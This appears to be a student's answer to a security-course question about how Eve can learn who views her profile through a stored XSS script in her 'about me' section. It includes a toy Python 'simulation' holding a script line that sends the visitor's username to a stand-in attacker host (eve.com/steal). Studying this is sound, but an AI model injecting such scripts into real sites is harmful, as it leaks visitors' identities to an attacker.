## Question A: Privacy Violation (2 points)

Eve can discover the usernames of users visiting her profile by including a malicious script in the *about me* section of her profile. This script can send a request to Eve's server with the username of the user visiting the profile. Here's how it works:

1. **HTML Injection**: Eve includes HTML content in her *about me* section. This content can include a `<script>` tag that executes JavaScript code.

2. **JavaScript Execution**: When a user visits Eve's profile, the JavaScript code in the *about me* section is executed in the context of the user's browser. This code can access the user's username, which is displayed at the corner of the page.

3. **Data Exfiltration**: The JavaScript code sends a request to Eve's server with the username of the user visiting the profile. This can be done using the `fetch` API or by creating an image tag with the username as a query parameter in the URL.

4. **Server Logging**: Eve's server logs the usernames received from the requests. By analyzing these logs, Eve can discover the usernames of users who visited her profile.

Here is the simulation of the attack:

```python
def simulate_xss_attack():
    # Simulate the scenario where Eve includes HTML content in the 'about me' section
    # The HTML content can include a script that sends a request to Eve's server with the username
    # of the user visiting the profile
    
    # Simulate the user visiting Eve's profile
    user_visiting = "Alice"
    
    # Simulate Eve's malicious script
    malicious_script = f"\n        <script>\n        // Send a request to Eve's server with the username\n        fetch('https://eve.com/steal?username={user_visiting}')\n        </script>\n    "
    
    # Simulate the response from Eve's server
    response = f"Username stolen: {user_visiting}"
    
    return response

# Run the simulation
result = simulate_xss_attack()
print(result)
```

The output of the simulation is:

```
Username stolen: Alice
```

This demonstrates how Eve can steal the usernames of users visiting her profile.